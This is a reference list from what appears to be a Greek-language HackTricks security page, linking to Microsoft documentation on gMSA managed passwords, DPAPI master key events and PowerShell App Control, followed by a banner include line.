- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Χαρακτηριστικό ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Λογαριασμοί υπηρεσίας διαχειριζόμενοι από ασφαλείς ομάδες](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Λειτουργίες που καταργήθηκαν από τα Windows client](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Χρησιμοποιήστε το App Control για την ασφάλεια του PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Συμβάν 4693 και κύρια κλειδιά DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Δημιουργία του msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
